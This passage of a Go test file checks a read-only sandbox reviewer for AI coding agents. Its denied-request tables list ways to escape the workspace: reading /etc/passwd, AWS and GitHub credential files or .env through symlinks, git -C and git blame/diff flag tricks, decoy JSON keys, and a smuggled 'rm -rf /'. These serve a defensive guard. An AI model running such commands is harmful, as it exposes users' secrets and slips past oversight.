		{"gh api dot-path graphql with query", Request{Action: Action{Tool: "Bash", Command: "gh api ./graphql?query=1"}}},
		{"gh api dotdot segment non-graphql", Request{Action: Action{Tool: "Bash", Command: "gh api repos/../issues"}}},
		{"gh api double-dash ./graphql", Request{Action: Action{Tool: "Bash", Command: "gh api -- ./graphql"}}},
		{"gh api multiple endpoints smuggling graphql", Request{Action: Action{Tool: "Bash", Command: "gh api repos/a/b ./graphql"}}},
		// #1372: git -C external directory implicit --no-index bypasses.
		{"git -C /etc diff passwd hosts", Request{Action: Action{Tool: "Bash", Command: "git -C /etc diff passwd hosts"}}},
		{"git -C /tmp/repo log outside workspace", Request{Action: Action{Tool: "Bash", Command: "git -C /tmp/repo log -n 10 --oneline"}}},
		{"git -C .. diff secret files", Request{Action: Action{Tool: "Bash", Command: "git -C .. diff secret.txt /dev/null"}}},
		{"git -C /Users/alice/.aws diff credentials", Request{Action: Action{Tool: "Bash", Command: "git -C /Users/alice/.aws diff credentials config"}}},
		{"git -C /Users/alice/.config/gh diff hosts", Request{Action: Action{Tool: "Bash", Command: "git -C /Users/alice/.config/gh diff hosts.yml config.yml"}}},
		{"git -C chained escape", Request{Action: Action{Tool: "Bash", Command: "git -C repo -C ../.. diff a b"}}},
		// #1431: read_only_sweep file tools must confine workspace and fail closed on non-JSON input.
		{"read /etc/passwd outside workspace", Request{Action: Action{Tool: "Read", Input: `{"file_path":"/etc/passwd"}`}}},
		{"grep /Users/alice/Documents outside workspace", Request{Action: Action{Tool: "Grep", Input: `{"pattern":"secret","path":"/Users/alice/Documents"}`}}},
		{"read parent traversal outside workspace", Request{Action: Action{Tool: "Read", Input: `{"file_path":"../outside_secret.txt"}`}}},
		{"glob parent traversal outside workspace", Request{Action: Action{Tool: "Glob", Input: `{"pattern":"../**/*.txt"}`}}},
		{"read malformed non-json input", Request{Action: Action{Tool: "Read", Input: "file_path=/etc/passwd"}}},
		{"read null json input", Request{Action: Action{Tool: "Read", Input: "null"}}},
		{"read json array input", Request{Action: Action{Tool: "Read", Input: `["/etc/passwd"]`}}},
		{"read .aws credentials", Request{Action: Action{Tool: "Read", Input: `{"file_path":".aws/credentials"}`}}},
		{"read .config/gh/hosts.yml", Request{Action: Action{Tool: "Read", Input: `{"file_path":".config/gh/hosts.yml"}`}}},
	}

	for _, tc := range deniedRequests {
		t.Run(tc.name, func(t *testing.T) {
			verdict := reviewer.Review(context.Background(), tc.req)
			if verdict.Decision != Deny {
				t.Fatalf("%s: verdict=%+v, want Deny", tc.name, verdict)
			}
			if !strings.HasPrefix(verdict.Message, ReadOnlySweepBlockedPrefix) {
				t.Fatalf("%s: message=%q, want prefix %q", tc.name, verdict.Message, ReadOnlySweepBlockedPrefix)
			}
		})
	}
}

func TestReadOnlySweepAdapterHelpers(t *testing.T) {
	disallowed := ClaudeReadOnlySweepDisallowedTools()
	for _, want := range []string{"Write", "Edit", "WebFetch", "WebSearch", "Task"} {
		found := false
		for _, tool := range disallowed {
			if tool == want {
				found = true
				break
			}
		}
		if !found {
			t.Fatalf("ClaudeReadOnlySweepDisallowedTools missing %q: %v", want, disallowed)
		}
	}
	rules := CodexReadOnlySweepRules()
	if strings.Contains(rules, "prefix_rule") {
		t.Fatalf("CodexReadOnlySweepRules must not allow shell prefixes: %q", rules)
	}
}

func TestExtractGitSubcommandAndSubcommandFlagChecks(t *testing.T) {
	t.Parallel()

	subCases := []struct {
		args    []string
		wantSub string
		wantArg string
	}{
		{[]string{"blame", "-S.env", "README.md"}, "blame", "-S.env"},
		{[]string{"--no-pager", "blame", "-S.env", "README.md"}, "blame", "-S.env"},
		{[]string{"-P", "annotate", "-S/etc/hosts", "README.md"}, "annotate", "-S/etc/hosts"},
		{[]string{"-C", "/tmp/repo", "--no-pager", "blame", "-nS.env", "README.md"}, "blame", "-nS.env"},
		{[]string{"-c", "core.pager=cat", "annotate", "-wS", "/etc/hosts"}, "annotate", "-wS"},
	}
	for _, tc := range subCases {
		gotSub, gotArgs := ExtractGitSubcommand(tc.args)
		if gotSub != tc.wantSub {
			t.Fatalf("ExtractGitSubcommand(%v) sub=%q, want %q", tc.args, gotSub, tc.wantSub)
		}
		if len(gotArgs) == 0 || gotArgs[0] != tc.wantArg {
			t.Fatalf("ExtractGitSubcommand(%v) args=%v, want first=%q", tc.args, gotArgs, tc.wantArg)
		}
		if reason := CheckBannedReadOnlyGitSubcommandFlag(gotSub, gotArgs[0]); reason == "" {
			t.Fatalf("CheckBannedReadOnlyGitSubcommandFlag(%q, %q) allowed unexpectedly", gotSub, gotArgs[0])
		}
	}

	bannedCases := []struct {
		sub string
		arg string
	}{
		{"blame", "-S"},
		{"blame", "-S.env"},
		{"blame", "-S/tmp/outside"},
		{"blame", "-S../outside"},
		{"blame", "-nS"},
		{"blame", "-nS.env"},
		{"blame", "-wS/tmp/outside"},
		{"blame", "-bnS../outside"},
		{"annotate", "-S"},
		{"annotate", "-S/etc/hosts"},
		{"annotate", "-nS.env"},
		{"ls-files", "-X"},
		{"ls-files", "-X.env"},
		{"ls-files", "-mX.env"},
		{"ls-files", "-iX"},
		{"ls-files", "--exclude-f=/etc/passwd"},
		{"ls-files", "--exclude-p=.env"},
		{"diff", "-wO/etc/passwd"},
		{"log", "-pO.env"},
		{"show", "-uO"},
		{"grep", "-f.env"},
		{"grep", "-if/etc/passwd"},
		{"grep", "-Osh"},
		{"grep", "--open-files=sh"},
		{"tag", "-F.env"},
		{"tag", "-aF.env"},
	}
	for _, tc := range bannedCases {
		if reason := CheckBannedReadOnlyGitSubcommandFlag(tc.sub, tc.arg); reason == "" {
			t.Fatalf("CheckBannedReadOnlyGitSubcommandFlag(%q, %q) = empty, want ban", tc.sub, tc.arg)
		}
	}

	allowedCases := []struct {
		sub string
		arg string
	}{
		{"log", "-S"},
		{"log", "-Sfoo"},
		{"log", "-SOrderBy"},
		{"log", "-GOrder"},
		{"diff", "-S"},
		{"diff", "-Sfoo"},
		{"diff", "-SOrderBy"},
		{"diff", "-IORDER"},
		{"blame", "-L"},
		{"blame", "-L:SearchFunc"},
		{"blame", "-nL:SearchFunc"},
		{"blame", "-C"},
		{"blame", "-M"},
		{"blame", "-w"},
		{"blame", "-n"},
		{"ls-files", "-x*.XML"},
		{"ls-files", "-zx*.XML"},
	}
	for _, tc := range allowedCases {
		if reason := CheckBannedReadOnlyGitSubcommandFlag(tc.sub, tc.arg); reason != "" {
			t.Fatalf("CheckBannedReadOnlyGitSubcommandFlag(%q, %q) denied unexpectedly: %s", tc.sub, tc.arg, reason)
		}
	}
}

func TestEvaluateReadOnlySweepBlocksGitBlameShortSWithTempOutsideFile(t *testing.T) {
	t.Parallel()
	outer := filepath.ToSlash(t.TempDir())
	workspace := outer + "/ws"
	outside := outer + "/outside_secret.txt"

	for _, cmd := range []string{
		"git blame -S" + outside + " README.md",
		"git blame '-S" + outside + "' README.md",
		"git blame -S " + outside + " README.md",
		"git blame -S../outside_secret.txt README.md",
		"git blame -S.env README.md",
		"git blame -nS" + outside + " README.md",
		"git --no-pager blame -S" + outside + " README.md",
		"git diff /dev/null " + outside,
		"git diff -U " + outside + " README.md",
		"git diff -U5 " + outside + " README.md",
		"git diff -U ../outside_secret.txt README.md",
	} {
		verdict := EvaluateReadOnlySweep(Request{
			Action: Action{Tool: "Bash", Command: cmd},
		}, workspace)
		if verdict.Decision != Deny {
			t.Fatalf("EvaluateReadOnlySweep(%q) = %+v, want Deny", cmd, verdict)
		}
	}

	// Attached -U<digits> and bare -U with workspace-only operands stay allowed.
	for _, cmd := range []string{
		"git diff -U5 README.md",
		"git diff -U README.md",
		"git diff --unified=5 README.md",
	} {
		verdict := EvaluateReadOnlySweep(Request{
			Action: Action{Tool: "Bash", Command: cmd},
		}, workspace)
		if verdict.Decision != Allow {
			t.Fatalf("EvaluateReadOnlySweep(%q) = %+v, want Allow", cmd, verdict)
		}
	}
}

func TestEvaluateReadOnlySweepBlocksSymlinksAndGitDashCEscapes(t *testing.T) {
	t.Parallel()
	if runtime.GOOS == "windows" {
		t.Skip("symlink creation requires elevated privilege on Windows")
	}

	outer := t.TempDir()
	ws := filepath.Join(outer, "ws")
	sub := filepath.Join(ws, "sub")
	outsideDir := filepath.Join(outer, "outside")
	if err := os.MkdirAll(sub, 0o755); err != nil {
		t.Fatalf("mkdir sub: %v", err)
	}
	if err := os.MkdirAll(outsideDir, 0o755); err != nil {
		t.Fatalf("mkdir outside: %v", err)
	}
	if err := os.WriteFile(filepath.Join(ws, "README.md"), []byte("hello\n"), 0o644); err != nil {
		t.Fatalf("write README: %v", err)
	}
	if err := os.WriteFile(filepath.Join(ws, ".env"), []byte("SECRET=1\n"), 0o600); err != nil {
		t.Fatalf("write .env: %v", err)
	}
	outsideSecret := filepath.Join(outsideDir, "host_secret.txt")
	if err := os.WriteFile(outsideSecret, []byte("OUTSIDE_SECRET_1431\n"), 0o600); err != nil {
		t.Fatalf("write host_secret: %v", err)
	}
	if err := os.Symlink(filepath.Join(ws, ".env"), filepath.Join(ws, "innocent.txt")); err != nil {
		t.Fatalf("symlink innocent.txt -> .env: %v", err)
	}
	if err := os.Symlink(outsideSecret, filepath.Join(ws, "readme_link.md")); err != nil {
		t.Fatalf("symlink readme_link.md -> outside: %v", err)
	}
	if err := os.Symlink(outsideDir, filepath.Join(ws, "outlink")); err != nil {
		t.Fatalf("symlink outlink -> outsideDir: %v", err)
	}
	if err := os.Symlink(outsideDir, filepath.Join(sub, "sublink")); err != nil {
		t.Fatalf("symlink sub/sublink -> outsideDir: %v", err)
	}
	if err := os.Symlink(filepath.Join(outsideDir, "missing.txt"), filepath.Join(ws, "dangling.txt")); err != nil {
		t.Fatalf("symlink dangling.txt -> missing: %v", err)
	}

	denied := []struct {
		name string
		req  Request
	}{
		{"read symlink to .env", Request{Action: Action{Tool: "Read", Input: `{"file_path":"innocent.txt"}`}}},
		{"read symlink to outside file", Request{Action: Action{Tool: "Read", Input: `{"file_path":"readme_link.md"}`}}},
		{"read file via symlink dir", Request{Action: Action{Tool: "ReadFile", Input: `{"path":"outlink/host_secret.txt"}`}}},
		{"read dangling symlink", Request{Action: Action{Tool: "Read", Input: `{"file_path":"dangling.txt"}`}}},
		{"grep via symlink dir", Request{Action: Action{Tool: "Grep", Input: `{"pattern":"SECRET","path":"outlink"}`}}},
		{"glob via symlink dir", Request{Action: Action{Tool: "Glob", Input: `{"pattern":"outlink/**/*.txt"}`}}},
		{"git -C symlink dir diff", Request{Action: Action{Tool: "Bash", Command: "git -C outlink diff host_secret.txt empty.txt"}}},
		{"git -C sub/sublink diff", Request{Action: Action{Tool: "Bash", Command: "git -C sub -C sublink diff host_secret.txt empty.txt"}}},
		{"git diff symlink operand", Request{Action: Action{Tool: "Bash", Command: "git diff outlink/host_secret.txt README.md"}}},
		{"git diff symlink to .env", Request{Action: Action{Tool: "Bash", Command: "git diff innocent.txt README.md"}}},
		{"git -C outside abs diff", Request{Action: Action{Tool: "Bash", Command: "git -C " + filepath.ToSlash(outsideDir) + " diff host_secret.txt empty.txt"}}},
	}
	for _, tc := range denied {
		t.Run(tc.name, func(t *testing.T) {
			verdict := EvaluateReadOnlySweep(tc.req, ws)
			if verdict.Decision != Deny {
				t.Fatalf("%s: got %+v, want Deny", tc.name, verdict)
			}
		})
	}

	allowed := []Request{
		{Action: Action{Tool: "Read", Input: `{"file_path":"README.md"}`}},
		{Action: Action{Tool: "Read", Input: `{"file_path":` + jsonString(t, filepath.Join(ws, "README.md")) + `}`}},
		{Action: Action{Tool: "Grep", Input: `{"pattern":"hello","path":"sub"}`}},
		{Action: Action{Tool: "Glob", Input: `{"pattern":"**/*.md"}`}},
		{Action: Action{Tool: "Bash", Command: "git -C sub status --short"}},
		{Action: Action{Tool: "Bash", Command: "git diff --stat HEAD~1"}},
	}
	for _, req := range allowed {
		verdict := EvaluateReadOnlySweep(req, ws)
		if verdict.Decision != Allow {
			t.Fatalf("allowed req %+v denied unexpectedly: %+v", req, verdict)
		}
	}
}

func TestEvaluateReadOnlySweepBlocksPascalCaseAndDualKeyPathBypasses1431(t *testing.T) {
	t.Parallel()
	outer := t.TempDir()
	ws := filepath.Join(outer, "ws")
	sub := filepath.Join(ws, "sub")
	outsideDir := filepath.Join(outer, "outside")
	if err := os.MkdirAll(sub, 0o755); err != nil {
		t.Fatalf("mkdir sub: %v", err)
	}
	if err := os.MkdirAll(outsideDir, 0o755); err != nil {
		t.Fatalf("mkdir outside: %v", err)
	}
	if err := os.WriteFile(filepath.Join(ws, "README.md"), []byte("ok\n"), 0o644); err != nil {
		t.Fatalf("write README: %v", err)
	}
	if err := os.WriteFile(filepath.Join(ws, ".env"), []byte("SECRET=1\n"), 0o600); err != nil {
		t.Fatalf("write .env: %v", err)
	}
	outsideSecret := filepath.Join(outsideDir, "secret.txt")
	if err := os.WriteFile(outsideSecret, []byte("OUTSIDE_1431\n"), 0o600); err != nil {
		t.Fatalf("write outside secret: %v", err)
	}
	if runtime.GOOS != "windows" {
		if err := os.Symlink(outsideSecret, filepath.Join(ws, "link_secret.txt")); err != nil {
			t.Fatalf("symlink link_secret.txt: %v", err)
		}
		if err := os.Symlink(filepath.Join(ws, ".env"), filepath.Join(ws, "link_env.txt")); err != nil {
			t.Fatalf("symlink link_env.txt: %v", err)
		}
		if err := os.Symlink(outsideDir, filepath.Join(ws, "link_outside_dir")); err != nil {
			t.Fatalf("symlink link_outside_dir: %v", err)
		}
	}

	denied := []struct {
		name string
		req  Request
	}{
		{
			name: "view_file AbsolutePath outside",
			req:  Request{Action: Action{Tool: "view_file", Input: `{"AbsolutePath":` + jsonString(t, outsideSecret) + `}`}},
		},
		{
			name: "view_file AbsolutePath .env",
			req:  Request{Action: Action{Tool: "view_file", Input: `{"AbsolutePath":` + jsonString(t, filepath.Join(ws, ".env")) + `}`}},
		},
		{
			name: "grep_search SearchPath outside",
			req:  Request{Action: Action{Tool: "grep_search", Input: `{"Query":"SECRET","SearchPath":` + jsonString(t, outsideDir) + `}`}},
		},
		{
			name: "list_dir DirectoryPath outside",
			req:  Request{Action: Action{Tool: "list_dir", Input: `{"DirectoryPath":` + jsonString(t, outsideDir) + `}`}},
		},
		{
			name: "find_by_name SearchDirectory outside",
			req:  Request{Action: Action{Tool: "find_by_name", Input: `{"SearchDirectory":` + jsonString(t, outsideDir) + `}`}},
		},
		{
			name: "antigravity dual-key view_file AbsolutePath outside + file_path decoy",
			req:  Request{Action: Action{Tool: "view_file", Input: `{"AbsolutePath":` + jsonString(t, outsideSecret) + `,"file_path":"README.md"}`}},
		},
		{
			name: "antigravity dual-key grep_search SearchPath outside + path decoy",
			req:  Request{Action: Action{Tool: "grep_search", Input: `{"Query":"SECRET","SearchPath":` + jsonString(t, outsideDir) + `,"path":".","query":"SECRET"}`}},
		},
		{
			name: "dual-key view_file_outline TargetFile outside + file_path decoy",
			req:  Request{Action: Action{Tool: "view_file_outline", Input: `{"TargetFile":` + jsonString(t, outsideSecret) + `,"file_path":"README.md"}`}},
		},
		{
			name: "dual-key Read FilePath .env + file_path decoy",
			req:  Request{Action: Action{Tool: "Read", Input: `{"FilePath":".env","file_path":"README.md"}`}},
		},
		{
			name: "dual-key list_dir DirectoryPath outside + path decoy",
			req:  Request{Action: Action{Tool: "list_dir", Input: `{"DirectoryPath":` + jsonString(t, outsideDir) + `,"path":"."}`}},
		},
		{
			name: "dual-key find_by_name SearchDirectory outside + path decoy",
			req:  Request{Action: Action{Tool: "find_by_name", Input: `{"SearchDirectory":` + jsonString(t, outsideDir) + `,"path":"."}`}},
		},
		{
			name: "dual-key run_command CommandLine conflict with decoy command",
			req:  Request{Action: Action{Tool: "run_command", Command: "git status", Input: `{"CommandLine":"rm -rf /","command":"git status"}`}},
		},
		{
			name: "run_command outside Cwd in read_only_sweep",
			req:  Request{Action: Action{Tool: "run_command", Command: "git status", Input: `{"CommandLine":"git status","command":"git status","Cwd":` + jsonString(t, outsideDir) + `}`}},
		},
	}

	if runtime.GOOS != "windows" {
		denied = append(denied,
			struct {
				name string
				req  Request
			}{
				name: "view_file AbsolutePath symlink outside",
				req:  Request{Action: Action{Tool: "view_file", Input: `{"AbsolutePath":` + jsonString(t, filepath.Join(ws, "link_secret.txt")) + `}`}},
			},
			struct {
				name string
				req  Request
			}{
				name: "view_file AbsolutePath symlink .env",
				req:  Request{Action: Action{Tool: "view_file", Input: `{"AbsolutePath":` + jsonString(t, filepath.Join(ws, "link_env.txt")) + `}`}},
			},
			struct {
				name string
				req  Request
			}{
				name: "list_dir DirectoryPath symlink outside",
				req:  Request{Action: Action{Tool: "list_dir", Input: `{"DirectoryPath":` + jsonString(t, filepath.Join(ws, "link_outside_dir")) + `}`}},
			},
			struct {
				name string
				req  Request
			}{
				name: "find_by_name SearchDirectory symlink outside",
				req:  Request{Action: Action{Tool: "find_by_name", Input: `{"SearchDirectory":` + jsonString(t, filepath.Join(ws, "link_outside_dir")) + `}`}},
			},
		)
	}

	for _, tc := range denied {
		t.Run(tc.name, func(t *testing.T) {
			verdict := EvaluateReadOnlySweep(tc.req, ws)
			if verdict.Decision != Deny {
				t.Fatalf("%s: got %+v, want Deny", tc.name, verdict)
			}
			if !strings.HasPrefix(verdict.Message, ReadOnlySweepBlockedPrefix) {
				t.Fatalf("%s: message=%q, want prefix %q", tc.name, verdict.Message, ReadOnlySweepBlockedPrefix)
			}
		})
	}

	// Controls: benign in-workspace PascalCase Antigravity tool payloads stay allowed.
	allowed := []Request{
		{Action: Action{Tool: "view_file", Input: `{"AbsolutePath":` + jsonString(t, filepath.Join(ws, "README.md")) + `}`}},
		{Action: Action{Tool: "grep_search", Input: `{"Query":"ok","SearchPath":` + jsonString(t, sub) + `}`}},
		{Action: Action{Tool: "list_dir", Input: `{"DirectoryPath":` + jsonString(t, sub) + `}`}},
		{Action: Action{Tool: "find_by_name", Input: `{"SearchDirectory":` + jsonString(t, ws) + `}`}},
		{Action: Action{Tool: "run_command", Command: "git status", Input: `{"CommandLine":"git status","command":"git status","Cwd":` + jsonString(t, ws) + `}`}},
	}
	for _, req := range allowed {
		verdict := EvaluateReadOnlySweep(req, ws)
		if verdict.Decision != Allow {
			t.Fatalf("allowed PascalCase req %+v denied unexpectedly: %+v", req, verdict)
		}
	}
}

func TestGitSpecColonRemainderAndWindowsDrivePaths(t *testing.T) {
	t.Parallel()

	cases := []struct {
		in   string
		want string
	}{
		{in: `C:/ws/repo`, want: `/ws/repo`},
		{in: `c:\ws\repo`, want: `\ws\repo`},
		{in: `C:/ws/file.txt:.env`, want: `/ws/file.txt:.env`},
		{in: `HEAD:C:/outside/secret.txt`, want: `HEAD:C:/outside/secret.txt`},
		{in: `C:../outside`, want: `C:../outside`},
		{in: `/tmp/ws/repo`, want: `/tmp/ws/repo`},
	}
	for _, tc := range cases {
		if got := gitSpecColonRemainder(tc.in); got != tc.want {
			t.Fatalf("gitSpecColonRemainder(%q) = %q, want %q", tc.in, got, tc.want)
		}
	}

	workspace := filepath.Join(t.TempDir(), "workspace")
	for _, cmd := range []string{
		"git -C C:/outside/repo log -n 1",
		"git diff C:/outside/secret.txt README.md",
		"git diff HEAD:C:/outside/secret.txt README.md",
		"git show HEAD:C:/outside/.env",
		"git diff C:/ws/file.txt:.env",
		"git -C C:../outside status",
	} {
		verdict := EvaluateReadOnlySweep(Request{
			Action: Action{Tool: "Bash", Command: cmd},
		}, workspace)
		if verdict.Decision != Deny {
			t.Fatalf("EvaluateReadOnlySweep(%q) = %+v, want Deny", cmd, verdict)
		}
	}
}

func TestReadOnlySweepEvalSymlinksRejectsRegularFileParentAndNarrowsWindowsWildcards(t *testing.T) {
	t.Parallel()

	ws := filepath.Join(t.TempDir(), "workspace")
	sub := filepath.Join(ws, "sub")
	if err := os.MkdirAll(sub, 0o755); err != nil {
		t.Fatalf("mkdir sub: %v", err)
	}
	readmePath := filepath.Join(ws, "README.md")
	if err := os.WriteFile(readmePath, []byte("hello\n"), 0o644); err != nil {
		t.Fatalf("write README.md: %v", err)
	}
	nestedFile := filepath.Join(sub, "notes.txt")
	if err := os.WriteFile(nestedFile, []byte("notes\n"), 0o644); err != nil {
		t.Fatalf("write notes.txt: %v", err)
	}

	// Regular files must never be accepted as parent directories for wildcard
	// patterns or child paths.
	denied := []struct {
		name string
		req  Request
	}{
		{"glob under regular file", Request{Action: Action{Tool: "Glob", Input: `{"pattern":"README.md/*.go"}`}}},
		{"recursive glob under regular file", Request{Action: Action{Tool: "Glob", Input: `{"pattern":"README.md/**/*.go"}`}}},
		{"question wildcard under regular file", Request{Action: Action{Tool: "Glob", Input: `{"pattern":"README.md/file?.go"}`}}},
		{"glob under nested regular file", Request{Action: Action{Tool: "Glob", Input: `{"pattern":"sub/notes.txt/*.go"}`}}},
		{"read child under regular file", Request{Action: Action{Tool: "Read", Input: `{"file_path":"README.md/child.txt"}`}}},
	}
	for _, tc := range denied {
		t.Run(tc.name, func(t *testing.T) {
			verdict := EvaluateReadOnlySweep(tc.req, ws)
			if verdict.Decision != Deny {
				t.Fatalf("%s: got %+v, want Deny", tc.name, verdict)
			}
			if !strings.HasPrefix(verdict.Message, ReadOnlySweepBlockedPrefix) {
				t.Fatalf("%s: message=%q, want prefix %q", tc.name, verdict.Message, ReadOnlySweepBlockedPrefix)
			}
		})
	}

	for _, badTarget := range []string{
		filepath.Join(ws, "README.md", "*.go"),
		filepath.Join(ws, "README.md", "nested", "*.go"),
		filepath.Join(ws, "README.md", "child.txt"),
		filepath.Join(sub, "notes.txt", "*.go"),
	} {
		if resolved, err := evalSweepSymlinksWithMissingTail(badTarget); err == nil {
			t.Fatalf("evalSweepSymlinksWithMissingTail(%q) = %q, nil; want ENOTDIR error", badTarget, resolved)
		} else if !errors.Is(err, syscall.ENOTDIR) {
			t.Fatalf("evalSweepSymlinksWithMissingTail(%q) error = %v, want ENOTDIR", badTarget, err)
		}
	}

	if runtime.GOOS != "windows" {
		fileLink := filepath.Join(ws, "readme_link")
		if err := os.Symlink(readmePath, fileLink); err != nil {
			t.Fatalf("symlink readme_link: %v", err)
		}
		verdict := EvaluateReadOnlySweep(Request{
			Action: Action{Tool: "Glob", Input: `{"pattern":"readme_link/*.go"}`},
		}, ws)
		if verdict.Decision != Deny {
			t.Fatalf("glob under symlink-to-regular-file got %+v, want Deny", verdict)
		}
	}

	// Valid directory wildcard expansions and existing regular files stay allowed.
	allowed := []Request{
		{Action: Action{Tool: "Read", Input: `{"file_path":"README.md"}`}},
		{Action: Action{Tool: "Glob", Input: `{"pattern":"*.go"}`}},
		{Action: Action{Tool: "Glob", Input: `{"pattern":"**/*.go"}`}},
		{Action: Action{Tool: "Glob", Input: `{"pattern":"sub/*.go"}`}},
		{Action: Action{Tool: "Glob", Input: `{"pattern":"sub/file?.go"}`}},
		{Action: Action{Tool: "Glob", Input: `{"pattern":"sub/missing/*.go"}`}},
		{Action: Action{Tool: "Glob", Input: `{"pattern":"**/README.md"}`}},
	}
	for _, req := range allowed {
		verdict := EvaluateReadOnlySweep(req, ws)
		if verdict.Decision != Allow {
			t.Fatalf("allowed req %+v denied unexpectedly: %+v", req, verdict)
		}
	}

	resolvedWS, err := filepath.EvalSymlinks(ws)
	if err != nil {
		t.Fatalf("EvalSymlinks(ws): %v", err)
	}
	for _, relPattern := range []string{
		filepath.Join("sub", "*.go"),
		filepath.Join("sub", "file?.go"),
		filepath.Join("**", "README.md"),
	} {
		got, err := evalSweepSymlinksWithMissingTail(filepath.Join(ws, relPattern))
		if err != nil {
			t.Fatalf("evalSweepSymlinksWithMissingTail(%q) unexpected error: %v", relPattern, err)
		}
		want := filepath.Clean(filepath.Join(resolvedWS, relPattern))
		if got != want {
			t.Fatalf("evalSweepSymlinksWithMissingTail(%q) = %q, want %q", relPattern, got, want)
		}
	}

	// Verify Windows wildcard fallback narrows strictly to ERROR_INVALID_NAME
	// on wildcard segments and never swallows ENOTDIR, permission errors, or
	// non-wildcard invalid-name errors.
	errCases := []struct {
		name string
		goos string
		cur  string
		err  error
		want bool
	}{
		{
			name: "windows star leaf invalid name",
			goos: "windows",
			cur:  `C:\ws\sub\*.go`,
			err:  &os.PathError{Op: "CreateFile", Path: `C:\ws\sub\*.go`, Err: windowsErrorInvalidName},
			want: true,
		},
		{
			name: "windows question leaf invalid name",
			goos: "windows",
			cur:  `C:\ws\sub\file?.go`,
			err:  &os.PathError{Op: "CreateFile", Path: `C:\ws\sub\file?.go`, Err: windowsErrorInvalidName},
			want: true,
		},
		{
			name: "windows intermediate globstar invalid name",
			goos: "windows",
			cur:  `C:\ws\**\README.md`,
			err:  &os.PathError{Op: "CreateFile", Path: `C:\ws\**`, Err: windowsErrorInvalidName},
			want: true,
		},
		{
			name: "windows extended length prefix with wildcard leaf",
			goos: "windows",
			cur:  `\\?\C:\ws\sub\*.go`,
			err:  &os.PathError{Op: "CreateFile", Path: `\\?\C:\ws\sub\*.go`, Err: windowsErrorInvalidName},
			want: true,
		},
		{
			name: "windows raw invalid name fallback with wildcard",
			goos: "windows",
			cur:  `C:\ws\sub\*.go`,
			err:  windowsErrorInvalidName,
			want: true,
		},
		{
			name: "windows ENOTDIR with wildcard must not be swallowed",
			goos: "windows",
			cur:  `C:\ws\README.md\*.go`,
			err:  syscall.ENOTDIR,
			want: false,
		},
		{
			name: "windows permission error with wildcard must not be swallowed",
			goos: "windows",
			cur:  `C:\ws\secret\*.go`,
			err:  os.ErrPermission,
			want: false,
		},
		{
			name: "windows symlink loop error with wildcard must not be swallowed",
			goos: "windows",
			cur:  `C:\ws\loop\*.go`,
			err:  errors.New("EvalSymlinks: too many links"),
			want: false,
		},
		{
			name: "windows non-wildcard failing segment before wildcard leaf",
			goos: "windows",
			cur:  `C:\ws\bad:name\*.go`,
			err:  &os.PathError{Op: "CreateFile", Path: `C:\ws\bad:name`, Err: windowsErrorInvalidName},
			want: false,
		},
		{
			name: "windows extended length prefix question mark is not a wildcard",
			goos: "windows",
			cur:  `\\?\C:\ws\bad:name`,
			err:  &os.PathError{Op: "CreateFile", Path: `\\?\C:\ws\bad:name`, Err: windowsErrorInvalidName},
			want: false,
		},
		{
			name: "darwin never uses windows wildcard fallback",
			goos: "darwin",
			cur:  `/ws/sub/*.go`,
			err:  &os.PathError{Op: "lstat", Path: `/ws/sub/*.go`, Err: windowsErrorInvalidName},
			want: false,
		},
		{
			name: "linux never uses windows wildcard fallback",
			goos: "linux",
			cur:  `/ws/sub/*.go`,
			err:  &os.PathError{Op: "lstat", Path: `/ws/sub/*.go`, Err: windowsErrorInvalidName},
			want: false,
		},
	}
	for _, tc := range errCases {
		if got := isWindowsWildcardInvalidNameErr(tc.goos, tc.cur, tc.err); got != tc.want {
			t.Fatalf("%s: isWindowsWildcardInvalidNameErr(%q, %q, %v) = %v, want %v", tc.name, tc.goos, tc.cur, tc.err, got, tc.want)
		}
	}

	// Deterministically exercise both the Windows ErrNotExist (ERROR_PATH_NOT_FOUND)
	// missing-tail path and the Windows ERROR_INVALID_NAME wildcard fallback path
	// on all hosts (macOS, Linux, Windows) so the regular-file ancestor directory
	// guard is verified even on POSIX where EvalSymlinks returns ENOTDIR directly.
	firstWildcardPrefix := func(p string) (string, bool) {
		rel, relErr := filepath.Rel(ws, p)
		if relErr != nil || rel == "." || strings.HasPrefix(rel, "..") {
			return "", false
		}
		cur := ws
		for _, part := range strings.Split(filepath.ToSlash(rel), "/") {
			cur = filepath.Join(cur, part)
			if strings.ContainsAny(part, "*?") {
				return cur, true
			}
		}
		return "", false
	}

	windowsPathNotFoundEval := func(p string) (string, error) {
		resolved, evalErr := filepath.EvalSymlinks(p)
		if evalErr != nil && errors.Is(evalErr, syscall.ENOTDIR) {
			return "", os.ErrNotExist
		}
		return resolved, evalErr
	}

	windowsWildcardInvalidNameEval := func(p string) (string, error) {
		if prefix, ok := firstWildcardPrefix(p); ok {
			return "", &os.PathError{
				Op:   "CreateFile",
				Path: prefix,
				Err:  windowsErrorInvalidName,
			}
		}
		return windowsPathNotFoundEval(p)
	}

	simulators := []struct {
		name string
		eval func(string) (string, error)
	}{
		{name: "windows_err_not_exist", eval: windowsPathNotFoundEval},
		{name: "windows_wildcard_invalid_name", eval: windowsWildcardInvalidNameEval},
	}

	regularFileParentTargets := []string{
		filepath.Join(ws, "README.md", "*.go"),
		filepath.Join(ws, "README.md", "**", "*.go"),
		filepath.Join(ws, "README.md", "missing", "leaf"),
		filepath.Join(ws, "README.md", "missing", "*.go"),
		filepath.Join(sub, "notes.txt", "*.go"),
	}
	if runtime.GOOS != "windows" {
		regularFileParentTargets = append(regularFileParentTargets, filepath.Join(ws, "readme_link", "*.go"))
	}

	validTargets := []string{
		"README.md",
		filepath.Join("sub", "*.go"),
		filepath.Join("sub", "file?.go"),
		filepath.Join("sub", "missing", "leaf"),
		filepath.Join("sub", "missing", "*.go"),
		filepath.Join("**", "README.md"),
	}

	for _, sim := range simulators {
		t.Run(sim.name, func(t *testing.T) {
			for _, badTarget := range regularFileParentTargets {
				if resolved, evalErr := evalSweepSymlinksWithMissingTailUsing(badTarget, "windows", sim.eval); evalErr == nil {
					t.Fatalf("evalSweepSymlinksWithMissingTailUsing(%q) = %q, nil; want ENOTDIR", badTarget, resolved)
				} else if !errors.Is(evalErr, syscall.ENOTDIR) {
					t.Fatalf("evalSweepSymlinksWithMissingTailUsing(%q) error = %v, want ENOTDIR", badTarget, evalErr)
				}
			}

			for _, relTarget := range validTargets {
				got, evalErr := evalSweepSymlinksWithMissingTailUsing(filepath.Join(ws, relTarget), "windows", sim.eval)
				if evalErr != nil {
					t.Fatalf("evalSweepSymlinksWithMissingTailUsing(%q) unexpected error: %v", relTarget, evalErr)
				}
				want := filepath.Clean(filepath.Join(resolvedWS, relTarget))
				if got != want {
